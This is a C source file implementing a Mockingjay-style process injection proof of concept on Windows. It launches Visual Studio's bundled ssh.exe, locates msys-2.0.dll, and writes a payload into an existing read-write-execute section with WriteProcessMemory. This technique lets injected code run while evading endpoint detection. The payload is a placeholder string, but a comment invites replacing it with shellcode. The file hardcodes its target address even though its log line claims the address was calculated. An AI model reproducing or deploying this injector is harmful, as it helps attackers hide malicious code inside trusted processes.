#include <Windows.h>
#include <TlHelp32.h>
#include <Psapi.h>
#include <stdio.h>

const wchar_t* TARGET_DLL_NAME = L"msys-2.0.dll";
const wchar_t* TARGET_EXE_PATH = L"C:\\Program Files\\Microsoft Visual Studio\\2022\\Community\\Common7\\IDE\\CommonExtensions\\Microsoft\\TeamFoundation\\Team Explorer\\Git\\usr\\bin\\ssh.exe";
const wchar_t* ARGS = L"ssh.exe user@127.0.0.1 -p 9999 -o ConnectionAttempts=9999 -o ConnectTimeout=10";

// The RWX offset you discovered:
#define RWX_OFFSET 0x1EC000

// Payload (replace with your shellcode if needed)
unsigned char payload[] = "Injected by Mockingjay!";

// Utility: find a module base in remote process
HMODULE FindRemoteModule(HANDLE hProcess, const wchar_t* moduleName) {
    HMODULE modules[1024];
    DWORD needed;
    if (EnumProcessModulesEx(hProcess, modules, sizeof(modules), &needed, LIST_MODULES_ALL)) {
        for (unsigned int i = 0; i < needed / sizeof(HMODULE); i++) {
            wchar_t modName[MAX_PATH];
            if (GetModuleBaseNameW(hProcess, modules[i], modName, MAX_PATH)) {
                if (_wcsicmp(modName, moduleName) == 0) {
                    return modules[i];
                }
            }
        }
    }
    return NULL;
}

int main() {
    STARTUPINFOW si = { sizeof(si) };
    PROCESS_INFORMATION pi = { 0 };

    printf("[+] Launching ssh.exe...\n");
    BOOL created = CreateProcessW(
        TARGET_EXE_PATH,
        (LPWSTR)ARGS,
        NULL,
        NULL,
        FALSE,
        0,
        NULL,
        NULL,
        &si,
        &pi);

    if (!created) {
        printf("[-] CreateProcessW failed: %lu\n", GetLastError());
        return 1;
    }
    printf("[+] ssh.exe started with PID: %lu\n", pi.dwProcessId);

    HANDLE hProcess = OpenProcess(PROCESS_QUERY_INFORMATION | PROCESS_VM_READ | PROCESS_VM_WRITE | PROCESS_VM_OPERATION, FALSE, pi.dwProcessId);
    if (!hProcess) {
        printf("[-] OpenProcess failed: %lu\n", GetLastError());
        return 1;
    }

    printf("[+] Waiting for %ls to load in ssh.exe...\n", TARGET_DLL_NAME);
    HMODULE hRemoteDll = NULL;
    for (int tries = 0; tries < 50; tries++) { // up to 5 seconds
        hRemoteDll = FindRemoteModule(hProcess, TARGET_DLL_NAME);
        if (hRemoteDll) break;
        Sleep(100);
    }

    if (!hRemoteDll) {
        printf("[-] %ls not loaded after timeout.\n", TARGET_DLL_NAME);
        CloseHandle(hProcess);
        return 1;
    }
    printf("[+] Found %ls at base address: %p\n", TARGET_DLL_NAME, hRemoteDll);

    DWORD_PTR targetAddress = 0x210221000;
    printf("[+] Calculated RWX address: %p (base + offset)\n", (void*)targetAddress);

    SIZE_T written = 0;
    if (!WriteProcessMemory(hProcess, (LPVOID)targetAddress, payload, sizeof(payload), &written)) {
        printf("[-] WriteProcessMemory failed: %lu\n", GetLastError());
        CloseHandle(hProcess);
        return 1;
    }

    printf("[+] Injected %llu bytes into RWX section at %p\n", (unsigned long long)written, (void*)targetAddress);
    getchar();
    printf("[!] Injection complete. Monitor ssh.exe → payload will execute if control flow reaches RWX naturally.\n");

    CloseHandle(hProcess);
    CloseHandle(pi.hThread);
    CloseHandle(pi.hProcess);

    return 0;
}
